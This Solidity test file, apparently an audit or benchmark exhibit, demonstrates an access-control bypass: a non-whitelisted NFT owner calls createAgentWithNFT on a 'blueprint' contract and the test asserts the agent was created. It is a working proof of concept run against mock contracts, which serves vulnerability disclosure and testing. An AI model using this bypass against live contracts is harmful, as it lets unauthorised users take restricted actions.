// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L13_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker = address(0xBEEF);
    uint256 internal tokenId = 1;
    bytes32 internal projId = bytes32(uint256(0x1234));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Admin configures the NFT contract (trusted admin action)
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // Attacker owns an NFT (normal setup for NFT owner)
        nft.mint(attacker, tokenId);

        // Attacker is not whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        // Prepare calldata for createAgentWithNFT
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            projId,
            "base64Proposal",
            address(0),
            "serverURL",
            tokenId
        );

        // Execute the forbidden action from the attacker
        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");

        // Forbidden effect: non-whitelisted attacker created an agent
        assertEq(blueprint.getLatestUserProjectID(attacker), projId, "agent not created");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
    }
}
